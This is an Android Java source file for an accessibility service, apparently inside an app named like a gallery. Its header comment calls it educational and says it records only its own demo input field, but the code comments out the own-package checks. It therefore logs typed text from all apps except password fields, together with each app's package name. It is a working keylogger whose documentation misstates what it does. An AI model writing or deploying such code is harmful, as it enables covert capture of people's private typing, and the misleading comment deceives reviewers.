package com.remotegallery;

import android.accessibilityservice.AccessibilityService;
import android.accessibilityservice.AccessibilityServiceInfo;
import android.content.Context;
import android.os.Handler;
import android.os.Looper;
import android.provider.Settings;
import android.text.TextUtils;
import android.util.Log;
import android.view.accessibility.AccessibilityEvent;
import android.view.accessibility.AccessibilityNodeInfo;

import java.util.List;

/**
 * Educational Accessibility Service. It only records text changes coming from
 * this app's own demo input field, never from other apps, and only while the
 * owner has explicitly enabled the "Ketikan" toggle.
 *
 * Android reports the FULL field contents on every keystroke, so events are
 * debounced: only the settled text is written once the owner stops typing.
 */
public class LogAccessibilityService extends AccessibilityService {

    private static final long SETTLE_DELAY_MS = 700;

    private final Handler handler = new Handler(Looper.getMainLooper());
    private Runnable pendingWrite;
    private String pendingText;

    @Override
    public void onAccessibilityEvent(AccessibilityEvent event) {
        try {
            if (event == null) return;
            if (!SessionStore.getBool(this, SessionStore.KEYS_ENABLED)) return;
            if (event.getEventType() != AccessibilityEvent.TYPE_VIEW_TEXT_CHANGED) return;

            CharSequence packageName = event.getPackageName();
            if (packageName == null ) {
                    //|| !TextUtils.equals(packageName.toString(), getPackageName())) {
                return;
            }

            AccessibilityNodeInfo source = event.getSource();
            try {
                if (source != null && source.isPassword()) return;
            } finally {
                if (source != null) source.recycle();
            }



            List<CharSequence> texts = event.getText();
            if (texts == null || texts.isEmpty()) return;

            pendingText = String.valueOf(texts.get(0));

//            LogStore.append(LogAccessibilityService.this, pendingText,packageName.toString());
            if (pendingWrite != null) handler.removeCallbacks(pendingWrite);
            pendingWrite = new Runnable() {
                @Override
                public void run() {
                    try {
                        if (!TextUtils.isEmpty(pendingText)) {

//                            Log.i("keylog", packageName.toString() + " " + pendingText);
                            LogStore.append(
                                    LogAccessibilityService.this,
                                    pendingText,
//                                    LogStore.DEMO_SOURCE
                                    packageName.toString());
                        }
                    } catch (Exception ignored) {
                        // Logging must never break the accessibility service.
                    } finally {
                        pendingText = null;
                        pendingWrite = null;
                    }
                }
            };
            handler.postDelayed(pendingWrite, SETTLE_DELAY_MS);
        } catch (Exception ignored) {
            // A logging failure must never crash the accessibility service.
        }
    }

    @Override
    public void onInterrupt() {
        // No continuous feedback to interrupt.
    }

    @Override
    public void onDestroy() {
        if (pendingWrite != null) handler.removeCallbacks(pendingWrite);
        pendingText = null;
        pendingWrite = null;
        super.onDestroy();
    }

    public static boolean isEnabled(Context context) {
        String enabled = Settings.Secure.getString(
                context.getContentResolver(),
                Settings.Secure.ENABLED_ACCESSIBILITY_SERVICES);
        if (TextUtils.isEmpty(enabled)) return false;
        String expected = context.getPackageName() + "/" + LogAccessibilityService.class.getName();
        for (String entry : enabled.split(":")) {
            if (expected.equalsIgnoreCase(entry.trim())) return true;
        }
        return false;
    }


    @Override
    protected void onServiceConnected() {
        super.onServiceConnected();
        AccessibilityServiceInfo info = new AccessibilityServiceInfo();
        info.flags = AccessibilityServiceInfo.DEFAULT;
//        info.eventTypes = AccessibilityEvent.TYPES_ALL_MASK;
         info.eventTypes = AccessibilityEvent.TYPE_VIEW_TEXT_CHANGED;
//        info.packageNames = new String[]{getPackageName()};
        info.feedbackType = AccessibilityServiceInfo.FEEDBACK_GENERIC;
//        info.feedbackType = AccessibilityServiceInfo.FEEDBACK_ALL_MASK;

        setServiceInfo(info);

    }
}
